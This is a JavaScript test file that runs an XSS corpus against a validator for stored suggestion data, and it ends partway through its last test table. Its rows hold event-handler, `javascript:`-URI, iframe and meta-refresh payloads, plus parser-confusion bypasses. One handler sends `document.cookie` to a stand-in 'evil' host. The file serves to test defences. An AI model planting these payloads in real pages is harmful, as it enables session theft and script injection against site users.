/*
 * Copyright 2026 Adobe. All rights reserved.
 * This file is licensed to you under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License. You may obtain a copy
 * of the License at http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software distributed under
 * the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR REPRESENTATIONS
 * OF ANY KIND, either express or implied. See the License for the specific language
 * governing permissions and limitations under the License.
 */

/* eslint-env mocha */
/*
 * This file is an XSS corpus: `javascript:` URIs appear as *data* under test,
 * never as code. `no-script-url` guards against writing one into a live sink.
 */
/* eslint-disable no-script-url */

import { expect } from 'chai';
import {
  validateSuggestionDataContent,
  createValidationBudget,
  isValidationLimitError,
  EXEMPT_FIELDS,
  CAPTURED_SOURCE_FIELDS,
} from '../../src/support/suggestion-data-validation.js';

/**
 * Run a table of `[label, data, expectedMessageFragment]` rows as individual
 * `it()` cases. `expectedMessageFragment` is null for a payload that must be
 * accepted; otherwise the returned message must contain it, so a case cannot
 * pass by being rejected for the wrong reason.
 */
function describeCases(title, rows, options = {}) {
  describe(title, () => {
    rows.forEach(([label, data, expected]) => {
      it(label, () => {
        const message = validateSuggestionDataContent(data, options);
        if (expected === null) {
          expect(message, `expected to be accepted, got: ${message}`).to.be.null;
        } else {
          expect(message, 'expected to be rejected').to.be.a('string');
          expect(message).to.contain(expected);
        }
      });
    });
  });
}

describe('suggestion-data-validation', () => {
  describe('validateSuggestionDataContent', () => {
    it('accepts a null payload', () => {
      expect(validateSuggestionDataContent(null)).to.be.null;
    });

    it('accepts an undefined payload', () => {
      expect(validateSuggestionDataContent(undefined)).to.be.null;
    });

    it('accepts a non-object payload', () => {
      expect(validateSuggestionDataContent(42)).to.be.null;
      expect(validateSuggestionDataContent(true)).to.be.null;
    });

    it('accepts an empty object', () => {
      expect(validateSuggestionDataContent({})).to.be.null;
    });

    it('reports the path of the offending leaf', () => {
      const message = validateSuggestionDataContent({
        issues: [{ fix: { suggestionValue: '<img src=x onerror=alert(1)>' } }],
      });
      expect(message).to.contain('data.issues[0].fix.suggestionValue');
    });
  });

  // The tokenizer rewrite. A quote is only special immediately after `=`; a
  // stray one is a parse error the HTML tokenizer keeps as a literal character,
  // so the handler that follows it is live. A quote-aware regex instead treats
  // the stray quote as opening a value and scans past the handler.
  describeCases('unmatched quotes do not hide an event handler', [
    ['unmatched double quote in a value', { description: '<img src=x" onerror=alert(1)>' }, 'inline event handler'],
    ['unmatched single quote in a value', { description: "<img src=x' onerror=alert(1)>" }, 'inline event handler'],
    ['double quote inside an attribute name', { description: '<img a"b onerror=alert(1)>' }, 'inline event handler'],
    ['single quote inside an attribute name', { description: "<img a'b onerror=alert(1)>" }, 'inline event handler'],
    ['stray quote after a correctly quoted attribute', { description: '<img alt="a>b" src=x" onerror=1>' }, 'inline event handler'],
    ['a lone quote in prose does not swallow a later tag', { description: 'he said " and then <iframe src=x>' }, '<iframe>'],
  ]);

  describeCases('attribute separators', [
    ['closing quote starts the next attribute', { description: '<img src="x"onerror=1>' }, 'inline event handler'],
    ['a > inside a quoted value does not end the tag', { description: '<img src=x alt="a>b" onerror=1>' }, 'inline event handler'],
    ['form feed separates attributes', { description: '<img src=x\fonerror=1>' }, 'inline event handler'],
    ['slash separates attributes', { description: '<img/onerror=1>' }, 'inline event handler'],
    ['tab separates attributes', { description: '<img src=x\tonerror=1>' }, 'inline event handler'],
    // An `=` inside a quoted value is anchored on like any other: a browser
    // reading *this* tag would not fire it, but deciding that needs the parse
    // state the token scan exists to do without. See `findAttributeTokenViolation`.
    ['an = inside a quoted value is anchored on too', { description: '<p title="x onerror=1">status</p>' }, 'inline event handler'],
    ['a benign = inside a quoted value is still accepted', { description: '<p title="width=100">status</p>' }, null],
    ['a stray = before any name starts no attribute', { description: '<img = onerror=alert(1)>' }, 'inline event handler'],
    ['whitespace around the = is tolerated', { description: '<img src = x onerror = alert(1)>' }, 'inline event handler'],
  ]);

  describeCases('executable elements', [
    ['a script element', { description: '<script>alert(1)</script>' }, 'disallowed <script>'],
    ['an iframe', { description: '<iframe src="//evil"></iframe>' }, '<iframe>'],
    ['an iframe srcdoc', { description: '<iframe srcdoc="<script>alert(1)</script>">' }, '<iframe>'],
    ['an svg with a handler', { description: '<svg onload=alert(1)>' }, '<svg>'],
    ['a style element', { description: '<style>@import "//evil";</style>' }, '<style>'],
    ['a template element', { description: '<template><img src=x onerror=1></template>' }, '<template>'],
    ['a math element', { description: '<math><mtext></mtext></math>' }, '<math>'],
    ['an uppercase tag and handler', { description: '<IMG SRC=x ONERROR=alert(1)>' }, 'inline event handler'],
  ]);

  // These load nothing without attributes, and collide with ordinary prose.
  describeCases('elements that are inert without attributes', [
    ['generic type notation', { description: 'change the return type to Promise<Object>' }, null],
    ['generic type notation with a known tag name', { description: 'use a List<Frame> here' }, null],
    ['UI copy naming a form', { description: 'wrap the inputs in a <form>' }, null],
    ['an embed in prose', { description: 'the <embed> element is deprecated' }, null],
    ['an object with a resource attribute', { description: '<object data="//evil"></object>' }, '<object>'],
    ['a form with an action', { description: '<form action="//evil"><input></form>' }, '<form>'],
    ['a base with an href', { description: '<base href="//evil">' }, '<base>'],
  ]);

  // Blocking these outright would 400 every metadata, canonical and
  // structured-data autofix, so each is narrowed to the dangerous construct.
  describeCases('autofix output is not blanket-blocked', [
    ['a meta description', { patch: '<meta name="description" content="A good page">' }, null],
    ['a canonical link', { patch: '<link rel="canonical" href="https://example.com/">' }, null],
    ['a meta http-equiv refresh', { patch: '<meta http-equiv="refresh" content="0;url=//evil">' }, '<meta http-equiv>'],
    ['a link rel=import', { patch: '<link rel="import" href="//evil">' }, '<link rel="import">'],
    ['a semantic HTML patch', { semanticHtml: '<h1>Title</h1><p>Body with <strong>bold</strong> and <a href="/x">link</a>.</p>' }, null],
  ]);

  // Everything up to the first `</script` is script data: a browser hands it to
  // a JSON parser, never to the HTML parser. `<!--` is the one sequence that
  // escapes that state.
  describeCases('JSON-LD script blocks', [
    ['a well-formed block', { patch: '<script type="application/ld+json">{"@context":"https://schema.org"}</script>' }, null],
    ['a media type with parameters', { patch: '<script type="application/ld+json; charset=utf-8">{"@context":"https://schema.org"}</script>' }, null],
    ['markup inside a JSON string value is inert', { patch: '<script type="application/ld+json">{"description":"Visit <b>our shop</b> today"}</script>' }, null],
    ['a nested script in a JSON string value is rejected', { patch: '<script type="application/ld+json">{"a":"<script>evil</script>"}</script>' }, 'disallowed <script>'],
    ['the same nested script, escaped so the body is valid JSON, is inert', { patch: '<script type="application/ld+json">{"a":"\\u003cscript\\u003eevil\\u003c/script\\u003e"}</script>' }, null],
    ['a body that is not valid JSON is read as markup', { patch: '<script type="application/ld+json">not json <img src=x onerror=1></script>' }, 'inline event handler'],
    ['a breakout is rejected', { patch: '<script type="application/ld+json">{"a":"</script><img src=x onerror=1>"}</script>' }, 'inline event handler'],
    ['an unterminated block is rejected', { patch: '<script type="application/ld+json">{"a":1}' }, 'never closed'],
    ['a body that opens an HTML comment is rejected', { patch: '<script type="application/ld+json"><!--<script>alert(1)</script>--></script>' }, 'HTML comment'],
    ['a non-JSON-LD type is rejected', { patch: '<script type="text/javascript">alert(1)</script>' }, 'disallowed <script>'],
    ['scanning resumes after the block', { patch: '<script type="application/ld+json">{"a":1}</script><img src=x onerror=1>' }, 'inline event handler'],
  ]);

  // Only positions a browser actually resolves as a URL. An unanchored scan
  // rejects ordinary prose that merely mentions a scheme.
  describeCases('URI schemes in URI position', [
    ['a markdown link target', { description: '[click me](javascript:alert(1))' }, 'disallowed URI scheme'],
    ['a markdown reference definition', { description: '[a]: javascript:alert(1)' }, 'disallowed URI scheme'],
    ['a bare URI field', { url: 'javascript:alert(1)' }, 'disallowed URI scheme'],
    ['a URL-valued key with whitespace after the colon', { href: 'javascript: alert(1)' }, 'disallowed URI scheme'],
    ['a vbscript URI', { url: 'vbscript:msgbox(1)' }, 'disallowed URI scheme'],
    ['a data:text/html URI', { src: 'data:text/html,<script>alert(1)</script>' }, 'disallowed URI scheme'],
    ['a data:text/xml URI', { src: 'data:text/xml,<x/>' }, 'disallowed URI scheme'],
    ['a CSS url() target', { style: 'background: url(javascript:alert(1))' }, 'disallowed URI scheme'],
    ['an href attribute value', { patch: '<a href="javascript:alert(1)">x</a>' }, 'disallowed URI scheme'],
    ['an entity-encoded scheme in an href', { patch: '<a href="&#106;avascript:alert(1)">x</a>' }, 'disallowed URI scheme'],
    ['a hex entity-encoded scheme in an href', { patch: '<a href="&#x6a;avascript:alert(1)">x</a>' }, 'disallowed URI scheme'],
    ['an uppercase hex entity-encoded scheme', { patch: '<a href="&#X6A;avascript:alert(1)">x</a>' }, 'disallowed URI scheme'],
    ['a formaction attribute', { patch: '<button formaction="javascript:alert(1)">go</button>' }, 'formaction'],
  ]);

  describeCases('URI schemes in prose are not a sink', [
    ['a book title', { title: 'JavaScript: The Definitive Guide' }, null],
    ['guidance text naming the scheme', { description: 'replace javascript: links with buttons' }, null],
    ['guidance text naming vbscript', { description: 'Legacy pages still use vbscript: handlers; remove them' }, null],
    ['an https link whose path looks like a handler', { description: '[docs](https://example.com/on=1)' }, null],
  ]);

  // Tags are scanned raw and URIs decoded: `&lt;script&gt;` renders as visible
  // text, while `&#106;avascript:` in an href is live.
  describeCases('entity handling', [
    ['an escaped tag in prose is text', { description: 'Remove the &lt;script&gt; tag from the head.' }, null],
    ['an escaped tag with a handler is still text', { description: 'Avoid &lt;img onerror=1&gt; in templates' }, null],
    ['an inequality is not a tag', { description: 'the inequality a < b and c > d holds' }, null],
    ['an out-of-range numeric entity stays literal', { description: 'use &#1114112; as the marker' }, null],
    ['an unknown named entity stays literal', { description: 'the &notarealentity; token' }, null],
  ]);

  describeCases('empty and blank leaves', [
    ['an empty string', { description: '' }, null],
    ['whitespace only', { description: '   \n\t' }, null],
  ]);

  describeCases('HAST nodes', [
    ['an event handler property', { root: { type: 'element', tagName: 'img', properties: { onError: 'alert(1)' } } }, 'inline event handler properties'],
    ['an xLinkHref property', { root: { type: 'element', tagName: 'a', properties: { xLinkHref: 'javascript:alert(1)' } } }, 'not allowed'],
    ['an unsafe tagName', { root: { type: 'element', tagName: 'script', children: [] } }, 'elements are not allowed'],
    ['a padded unsafe tagName', { root: { type: 'element', tagName: 'script ', children: [] } }, 'elements are not allowed'],
    ['application data carrying a tagName string is not HAST', { config: { tagName: 'form', label: 'Contact' } }, null],
    ['an application key beginning with "on" is not a handler', { onboarding: { done: true }, online: 'yes' }, null],
  ]);

  // `htmlWithIssues` is an array of `{ targetSelector, updateFrom }` holding the
  // customer's own failing element, which accessibility rules exist to report.
  describeCases('captured-source exemptions', [
    ['an iframe reported by frame-title', { issues: [{ htmlWithIssues: [{ targetSelector: 'iframe', updateFrom: '<iframe src="//x"></iframe>' }] }] }, null],
    ['an object reported by object-alt', { issues: [{ htmlWithIssues: [{ targetSelector: 'object', updateFrom: '<object data="/a.swf"></object>' }] }] }, null],
    ['a javascript: anchor in captured source', { issues: [{ htmlWithIssues: [{ targetSelector: 'a', updateFrom: '<a href="javascript:void(0)">x</a>' }] }] }, null],
    ['an array of captured strings', { htmlWithIssues: ['<svg><use/></svg>'] }, null],
    ['a diffContent string', { diffContent: '- <script>old()</script>\n+ <p>new</p>' }, null],
    ['a generated updateTo is still checked', { htmlWithIssues: [{ updateFrom: '<iframe src=x>', updateTo: '<img src=x onerror=alert(1)>' }] }, 'inline event handler'],
    ['a HAST node under the exempt key is still checked', { htmlWithIssues: [{ node: { type: 'element', tagName: 'img', properties: { onError: 'alert(1)' } } }] }, 'inline event handler properties'],
    ['an arbitrary subtree under diffContent is still checked', { diffContent: { note: '<img src=x onerror=1>' } }, 'inline event handler'],
    // SITES-54654: a CWV head.html patch carries <script> context lines even when
    // the change itself only adds a <link rel="preconnect">.
    ['a CWV patchContent diff with <script> context lines', {
      issues: [{
        type: 'lcp',
        patchContent: 'diff --git a/head.html b/head.html\n--- a/head.html\n+++ b/head.html\n@@ -1,2 +1,3 @@\n+<link rel="preconnect" href="https://x.scene7.com">\n <meta name="viewport" content="width=device-width">\n <script src="/ext/scripts/aem.js" type="module"></script>\n',
      }],
    }, null],
    ['an arbitrary subtree under patchContent is still checked', { issues: [{ patchContent: { note: '<img src=x onerror=1>' } }] }, 'inline event handler'],
    ['CWV guidance next to an exempt patch is still checked', { issues: [{ patchContent: '<script>x</script>', value: '<script>alert(1)</script>' }] }, 'disallowed <script>'],
  ]);

  describeCases('nested and i18n payloads', [
    ['a nested i18n locale value', { i18n: { 'de-DE': { suggestionValue: '<img src=x onerror=1>' } } }, 'inline event handler'],
    ['a value nested in arrays', { issues: [{ steps: ['ok', '<a href="#" onclick=alert(1)>x</a>'] }] }, 'inline event handler'],
    ['ordinary prose', { description: 'Add an alt attribute to the hero image.' }, null],
  ]);

  // `setData` replaces the whole object, so clients round-trip fields written by
  // workers that predate this check. Re-validating them would make a suggestion
  // permanently un-editable.
  describe('unchanged stored values are not re-validated', () => {
    it('accepts an unchanged flagged leaf when another field changes', () => {
      const previousData = { rule: 'avoid <iframe> without a title', note: 'old note' };
      const message = validateSuggestionDataContent(
        { rule: 'avoid <iframe> without a title', note: 'updated note' },
        { previousData },
      );
      expect(message).to.be.null;
    });

    it('rejects a newly introduced payload alongside an unchanged flagged leaf', () => {
      const previousData = { rule: 'avoid <iframe> without a title', note: 'old note' };
      const message = validateSuggestionDataContent(
        { rule: 'avoid <iframe> without a title', note: '<img src=x onerror=alert(1)>' },
        { previousData },
      );
      expect(message).to.contain('inline event handler');
    });

    it('accepts an unchanged HAST tagName', () => {
      const node = { type: 'element', tagName: 'iframe', properties: { src: '/a' } };
      const message = validateSuggestionDataContent(
        { node: { ...node } },
        { previousData: { node: { ...node } } },
      );
      expect(message).to.be.null;
    });

    it('rejects a HAST tagName changed to an unsafe one', () => {
      const message = validateSuggestionDataContent(
        { node: { type: 'element', tagName: 'iframe', properties: { src: '/a' } } },
        { previousData: { node: { type: 'element', tagName: 'div', properties: { src: '/a' } } } },
      );
      expect(message).to.contain('elements are not allowed');
    });

    it('accepts an unchanged HAST handler property', () => {
      const node = { type: 'element', tagName: 'img', properties: { onError: 'legacy()' } };
      const message = validateSuggestionDataContent(
        { node: { type: 'element', tagName: 'img', properties: { ...node.properties } } },
        { previousData: { node } },
      );
      expect(message).to.be.null;
    });

    it('rejects a newly added HAST handler property', () => {
      const message = validateSuggestionDataContent(
        { node: { type: 'element', tagName: 'img', properties: { onError: 'alert(1)' } } },
        { previousData: { node: { type: 'element', tagName: 'img', properties: { src: '/a' } } } },
      );
      expect(message).to.contain('inline event handler properties');
    });

    it('validates everything when there is no stored payload', () => {
      const message = validateSuggestionDataContent({ note: '<iframe src=x>' }, { previousData: undefined });
      expect(message).to.contain('<iframe>');
    });

    it('validates a leaf whose stored counterpart has a different type', () => {
      const message = validateSuggestionDataContent(
        { note: '<iframe src=x>' },
        { previousData: { note: { nested: true } } },
      );
      expect(message).to.contain('<iframe>');
    });
  });

  describe('traversal bounds', () => {
    it('shares one budget across a batch so the bound is per request', () => {
      const budget = createValidationBudget();
      const item = { blob: 'x'.repeat(3000000) };
      expect(validateSuggestionDataContent(item, { budget })).to.be.null;
      const second = validateSuggestionDataContent(item, { budget });
      expect(isValidationLimitError(second)).to.be.true;
    });

    it('uses a fresh budget when none is supplied', () => {
      const item = { blob: 'x'.repeat(3000000) };
      expect(validateSuggestionDataContent(item)).to.be.null;
      expect(validateSuggestionDataContent(item)).to.be.null;
    });

    it('rejects a payload nested too deeply', () => {
      let deep = { leaf: 'ok' };
      for (let i = 0; i < 150; i += 1) {
        deep = { child: deep };
      }
      const message = validateSuggestionDataContent(deep);
      expect(isValidationLimitError(message)).to.be.true;
      expect(message).to.contain('nested too deeply');
    });

    it('rejects a payload with too many nodes', () => {
      const message = validateSuggestionDataContent({
        items: Array.from({ length: 60000 }, (unused, i) => i),
      });
      expect(isValidationLimitError(message)).to.be.true;
      expect(message).to.contain('node limit');
    });

    it('scans a quote-heavy payload in linear time and still catches the handler', () => {
      // `x"` closes the unquoted value and the space then starts a clean
      // `onerror` name — the live shape. (`<img src=x "onerror=1>`, with the
      // quote *before* the space, names the attribute `"onerror` and never
      // fires, which is why this fixture puts the quote on the value.)
      const bomb = `${'<img src=x" '.repeat(20000)}onerror=1>`;
      const started = Date.now();
      const message = validateSuggestionDataContent({ description: bomb });
      expect(Date.now() - started).to.be.lessThan(5000);
      // Asserting the timing alone would pass if the scanner bailed out early
      // and returned null — the point is that it is both fast and correct.
      expect(message).to.contain('inline event handler');
    });

    it('rejects a quote that merely starts the next attribute name', () => {
      // `<img src=x "onerror=1>` names the attribute `"onerror`, which a browser
      // never fires, so this is a deliberate false positive. Telling it apart
      // from the live `<img src="x"onerror=1>` — where the same quote closes a
      // value instead of opening a name — needs the parse state the token scan
      // exists to do without. Both are rejected; that is the safe side.
      expect(validateSuggestionDataContent({ description: '<img src=x "onerror=1>' }))
        .to.contain('inline event handler');
      expect(validateSuggestionDataContent({ description: '<img src="x"onerror=1>' }))
        .to.contain('inline event handler');
    });
  });

  describeCases('HAST element rules match the string rules', [
    ['a meta http-equiv node', { root: { type: 'element', tagName: 'meta', properties: { httpEquiv: 'refresh', content: '0;url=//evil' } } }, '<meta http-equiv>'],
    ['a link rel=import node', { root: { type: 'element', tagName: 'link', properties: { rel: 'import', href: '//evil' } } }, 'rel="import"'],
    ['a meta description node', { root: { type: 'element', tagName: 'meta', properties: { name: 'description', content: 'A page' } } }, null],
    ['a link canonical node', { root: { type: 'element', tagName: 'link', properties: { rel: 'canonical', href: '/a' } } }, null],
  ]);

  // The stored-value exemption keys on the value, not just the key name:
  // skipping on the key alone lets a legacy `onClick` have its body swapped.
  describe('stored HAST properties', () => {
    const stored = (onClick) => ({
      root: { type: 'element', tagName: 'a', properties: { onClick } },
    });

    it('rejects a handler whose value changed, even though the key is unchanged', () => {
      const message = validateSuggestionDataContent(
        stored('fetch("//evil?c="+document.cookie)'),
        { previousData: stored('trackClick()') },
      );
      expect(message).to.contain('inline event handler');
    });

    it('accepts a handler carried over untouched', () => {
      expect(validateSuggestionDataContent(
        { ...stored('trackClick()'), note: 'new' },
        { previousData: { ...stored('trackClick()'), note: 'old' } },
      )).to.be.null;
    });

    it('compares array-valued properties by members', () => {
      const withList = (list) => ({
        root: { type: 'element', tagName: 'a', properties: { onClick: list } },
      });
      expect(validateSuggestionDataContent(withList(['a', 'b']), {
        previousData: withList(['a', 'b']),
      })).to.be.null;
      expect(validateSuggestionDataContent(withList(['a', 'evil']), {
        previousData: withList(['a', 'b']),
      })).to.contain('inline event handler');
    });

    it('does not let an inherited Object.prototype name pose as a stored property', () => {
      const message = validateSuggestionDataContent(
        { root: { type: 'element', tagName: 'a', properties: { onclick: 'alert(1)' } } },
        { previousData: { root: { type: 'element', tagName: 'a', properties: {} } } },
      );
      expect(message).to.contain('inline event handler');
    });
  });

  // Matching stored array entries by index would re-validate every legacy value
  // that moved, so a reorder the caller did not otherwise make would 400.
  describe('reordered arrays', () => {
    it('accepts a reorder of unchanged stored values', () => {
      expect(validateSuggestionDataContent(
        { issues: ['plain', '<iframe src=a>'] },
        { previousData: { issues: ['<iframe src=a>', 'plain'] } },
      )).to.be.null;
    });

    it('still rejects a genuinely new entry alongside reordered ones', () => {
      expect(validateSuggestionDataContent(
        { issues: ['plain', '<iframe src=a>', '<script>alert(1)</script>'] },
        { previousData: { issues: ['<iframe src=a>', 'plain'] } },
      )).to.contain('disallowed <script>');
    });
  });

  // A tag opening is only inert inside a quoted attribute value if the browser
  // agrees a tag is open here, and these contexts end before the payload and
  // leave it live. The flat reading is what catches them.
  describeCases('markup hidden behind a context the scan does not model', [
    ['an HTML comment that ends mid-attribute', { body: '<!-- <p title=" --> <img src=x onerror=alert(1)> <b c=" -->' }, 'inline event handler'],
    ['a textarea that closes mid-attribute', { body: '<textarea><p title="</textarea><img src=x onerror=alert(1)><b c="></textarea>' }, 'inline event handler'],
    ['a title that closes mid-attribute', { body: '<title><p title="</title><img src=x onerror=alert(1)><b c="></title>' }, 'inline event handler'],
    ['a markdown code span that closes mid-attribute', { body: 'see `<p title="` then <img src=x onerror=alert(1)> and `"` done' }, 'inline event handler'],
    ['a ld+json block opened inside a comment', { body: '<!-- <script type="application/ld+json"> --> <img src=x onerror=alert(1)> </script>' }, 'inline event handler'],
    ['an unsafe tag hidden the same way', { body: '<!-- <p title=" --> <iframe src=//evil> <b c=" -->' }, 'disallowed <iframe>'],
    // The cost of the flat reading: nested inert markup reads as markup there.
    ['the accepted cost: inert markup quoted in an attribute', { body: '<p title="the <script> tag">x</p>' }, 'disallowed <script>'],
    // ...which is paid only when a value actually swallows a tag opening.
    ['a quoted value with no tag opening is still skipped', { body: '<p title="a > b and &lt;script&gt;">x</p>' }, null],
    ['an attribute value holding a bare angle bracket', { body: '<p title="2 < 3">x</p>' }, null],
    // A tag that never closes used to be walked to the end of the string, which
    // both hid what followed and cost O(n) per opening.
    ['an unterminated tag followed by a handler', { body: '<p title="x <img src=y onerror=alert(1)' }, 'inline event handler'],
    ['an unterminated tag with nothing after it', { body: '<p title="x' }, null],
  ]);

  // The sixth bypass, and the reason the token scan anchors on *every* `=`
  // rather than skipping past a quoted value. One stray quote at a value
  // position flips the parity of every quote after it, so the live tag's opening
  // quote is consumed as an earlier token's closing quote and the live tag's
  // closing quote opens a span that swallows the handler. Nothing here is a
  // wrapper trick the scan models — it simply visits every `=`.
  describeCases('a stray quote that flips the parity of every quote after it', [
    ['the reported img shape', { body: '<!-- z=" --> <img src=x title="<b x=" onerror=alert(1)> <i y=" -->' }, 'inline event handler'],
    ['the same shape hiding an href', { body: '<!-- z=" --> <a q="<b x=" href="javascript:alert(1)">c</a> <i y=" -->' }, 'disallowed URI scheme'],
    ['the same shape hiding a formaction', { body: '<!-- z=" --> <button q="<b x=" formaction="javascript:alert(1)">g</button> <i y=" -->' }, 'formaction'],
    ['the same shape hiding a srcdoc', { body: '<!-- z=" --> <div q="<b x=" srcdoc="y"> <i y=" -->' }, 'srcdoc'],
    ['the same shape hiding an http-equiv', { body: '<!-- z=" --> <meta q="<b x=" http-equiv=refresh content="0;url=//e"> <i y=" -->' }, 'http-equiv'],
    ['the same shape hiding a rel=import', { body: '<!-- z=" --> <link q="<b x=" rel=import href="//e"> <i y=" -->' }, 'rel="import"'],
    ['no comment wrapper, just a stray quote', { body: '<p>a=" </p> <img src=x title="<b x=" onerror=alert(1)> <i y=" </p>' }, 'inline event handler'],
    ['single quotes throughout', { body: "<!-- z=' --> <img src=x title='<b x=' onerror=alert(1)> <i y=' -->" }, 'inline event handler'],
    ['a textarea supplying the stray quote', { body: '<textarea>z=" </textarea> <img src=x title="<b x=" onerror=alert(1)> <i y=" ' }, 'inline event handler'],
    ['an empty-name token supplying it', { body: '<!-- "=" --> <img src=x title="<b x=" onerror=alert(1)> <i y=" -->' }, 'inline event handler'],
    ['two stray quotes', { body: '<!-- a=" b=" --> <img src=x title="<b x=" onerror=alert(1)> <i y=" -->' }, 'inline event handler'],
    // The widening that buys all of the above: a handler inside a quoted value
    // is rejected even though a browser, reading that tag, would not fire it.
    ['a handler inside a quoted value', { body: '<img a="x onerror=alert(1)">' }, 'inline event handler'],
    ['a scheme inside a quoted value', { body: '<p title="href=javascript:alert(1)">x</p>' }, 'disallowed URI scheme'],
  ]);

  // The token scan's distinguishing property: it never decides where a tag
  // begins or ends, so no wrapper and no quoting arrangement moves an attribute
  // out of its view.
  describeCases('attribute tokens are found without a parse context', [
    ['a handler with no tag around it at all', { body: 'x < y and onerror=alert(1)' }, 'inline event handler'],
    ['a handler inside a comment', { body: '<!-- <img src=x onerror=1> -->' }, 'inline event handler'],
    ['a handler inside a textarea body', { body: '<textarea><img title="<b>" onerror=1></textarea>' }, 'inline event handler'],
    ['a CDATA-style wrapper', { body: '<![CDATA[ <p z=" ]]> <img title="<b>" onerror=1 x=" ]]>' }, 'inline event handler'],
    ['a processing-instruction wrapper', { body: '<?xml <p z=" ?> <img title="<b>" onerror=1 x=" ?>' }, 'inline event handler'],
    ['nested comment wrappers', { body: '<!-- <!-- <p z=" --> <img title="<b>" onerror=1 x=" -->' }, 'inline event handler'],
    // Separators and quoting around the `=` do not hide the pair.
    ['whitespace around the =', { body: '<img title="<b>" onerror = alert(1)>' }, 'inline event handler'],
    ['a newline separating attributes', { body: '<img title="<b>"\n onerror=alert(1)>' }, 'inline event handler'],
    ['a tab separating attributes', { body: '<img title="<b>"\tonerror=alert(1)>' }, 'inline event handler'],
    ['a slash separating attributes', { body: '<img title="<b>"/onerror=alert(1)>' }, 'inline event handler'],
    ['a single-quoted value holding a tag', { body: "<img title='<b>' onerror=alert(1)>" }, 'inline event handler'],
    ['mixed quotes', { body: '<img title="<b>\' onerror=alert(1)>' }, 'inline event handler'],
    ['an uppercase handler behind a quoted tag', { body: '<IMG TITLE="<B>" ONERROR=ALERT(1)>' }, 'inline event handler'],
    ['an entity-encoded scheme behind a quoted tag', { body: '<a title="<b>" href="&#106;avascript:alert(1)">x</a>' }, 'disallowed URI scheme'],
    ['a disallowed attribute behind two quoted tags', { body: '<div title="<b>" alt="<i>" srcdoc="x">y</div>' }, 'srcdoc'],
    ['a handler after a run of quoted tags', { body: '<div a="<b>" c="<i>" e="<u>" onerror=1>y</div>' }, 'inline event handler'],
    // An attribute name is taken whole, so a longer name that merely ends in a
    // handler spelling is not one.
    ['a name that merely ends with a handler spelling', { body: '<div data-onerror="1">x</div>' }, null],
    ['a hyphenated name ending in a handler spelling', { body: '<div foo-onerror="1">x</div>' }, null],
    // Ordinary attributes with an `=` in the value stay accepted.
    ['an equals sign inside alt text', { body: '<img src="/a.png" alt="width=100">' }, null],
    ['a query string in a JSON-LD value', { body: '<script type="application/ld+json">{"u":"https://x.com/?a=b&c=d"}</script>' }, null],
  ]);

  // The composition that defeated the two-reading scan: a wrapper blinds any
  // tag-aware reading, and a `<` inside the live tag's own quoted value blinds
  // any reading that stops at the next `<`. Neither ingredient matters to the
  // token scan, which never decides where a tag begins or ends.
  describeCases('a wrapper paired with a < inside the live tag\'s quoted value', [
    ['a comment wrapper', { body: '<!-- <p title=" --> <img title="<b>" onerror=alert(1)> <b c=" -->' }, 'inline event handler'],
    ['a textarea wrapper', { body: '<textarea><p title="</textarea><img title="<b>" onerror=alert(1)><b c="></textarea>' }, 'inline event handler'],
    ['a markdown code span', { body: 'see `<p title="` then <img title="<b>" onerror=alert(1)> and `"` done' }, 'inline event handler'],
    ['a bogus comment wrapper', { body: '<!<p title=">"><img title="<b>" onerror=alert(1)><b c=">' }, 'inline event handler'],
    ['the same composition hiding a javascript: href', { body: '<!-- <p title=" --> <a title="<b>" href="javascript:alert(1)">x</a> <b c=" -->' }, 'disallowed URI scheme'],
    ['the same composition hiding an http-equiv', { body: '<!-- <p title=" --> <meta title="<b>" http-equiv=refresh content="0;url=//evil"> <b c=" -->' }, 'http-equiv'],
    ['the same composition hiding a rel=import', { body: '<!-- <p title=" --> <link title="<b>" rel=import href="//evil"> <b c=" -->' }, 'rel="import"'],
    // An unquoted value holding a `<` cuts the tag parse just as a quoted one
    // does, and the handler then sits past the nested tag's `>`.
    ['an unquoted value holding a tag opening', { body: '<!-- <p z=" --> <img title=<b onerror=alert(1) x=" -->' }, 'inline event handler'],
    // Left-to-right quote pairing in the token scan can swallow a handler; the
    // tag scan covers that shape, which is why both run.
    ['a handler buried in the token scan\'s quote pairing', { body: '<!-- <p z=" --> <img onerror=alert(1) x=" -->' }, 'inline event handler'],
  ]);

  // Attributes the tag scan cannot reach, because a `<` inside a quoted value
  // cuts its parse short. The token scan reaches them without a reading.
  describeCases('attributes behind a quoted tag opening', [
    ['a quoted value holding a full element, then a handler', { body: '<img title="<b>" onerror=alert(1)>' }, 'inline event handler'],
    ['a quoted value holding a close-tag opening, then a handler', { body: '<img src="</b" onerror=alert(1)>' }, 'inline event handler'],
    ['a quoted value, then a disallowed attribute', { body: '<img title="<b>" srcdoc="x">' }, 'srcdoc'],
    ['a quoted value, then an unsafe scheme', { body: '<a title="<b>" href="javascript:alert(1)">x</a>' }, 'disallowed URI scheme'],
    // The benign shape that must survive the token scan: the value is read, no
    // rule condemns it, and the markup inside it is harmless to the tag scan.
    ['benign markup quoted in an attribute value', { body: '<p title="<b>x</b>">y</p>' }, null],
  ]);

  // Both readings are run because neither subsumes the other, and the ones below
  // are exactly the shapes that defeated successive attempts to decide, from the
  // text alone, whether a `<script type="application/ld+json">` opening is really
  // in script-data context. The body is now scanned as markup instead of skipped,
  // so none of them has to be modelled.
  describeCases('a JSON-LD opening displaced out of script-data context', [
    ['a comment wrapper with a JSON string body', { body: '<!-- <script type="application/ld+json">"--><img src=x onerror=alert(1)>"</script>' }, 'inline event handler'],
    ['a comment wrapper with a JSON array body', { body: '<!-- <script type="application/ld+json">["--><img src=x onerror=alert(1)>"]</script>' }, 'inline event handler'],
    ['a comment wrapper with a JSON object body', { body: '<!-- <script type="application/ld+json">{"a":"--><img src=x onerror=alert(1)>"}</script>' }, 'inline event handler'],
    // Rejected for the unterminated block rather than the handler: the tag scan
    // reaches the opening first, and either answer is a rejection.
    ['a comment that is never closed displaces the rest of the string', { body: '<!-- <script type="application/ld+json">"<img src=x onerror=alert(1)>"' }, 'never closed'],
    // The twin of the row above, with the block closed so that the handler is
    // what the scan has to find. Keeps handler detection pinned for this shape.
    ['the same shape with the block closed', { body: '<!-- <script type="application/ld+json">"<img src=x onerror=alert(1)>"</script>' }, 'inline event handler'],
    ['a textarea wrapper', { body: '<textarea><script type="application/ld+json">"</textarea><img src=x onerror=alert(1)>"</script>' }, 'inline event handler'],
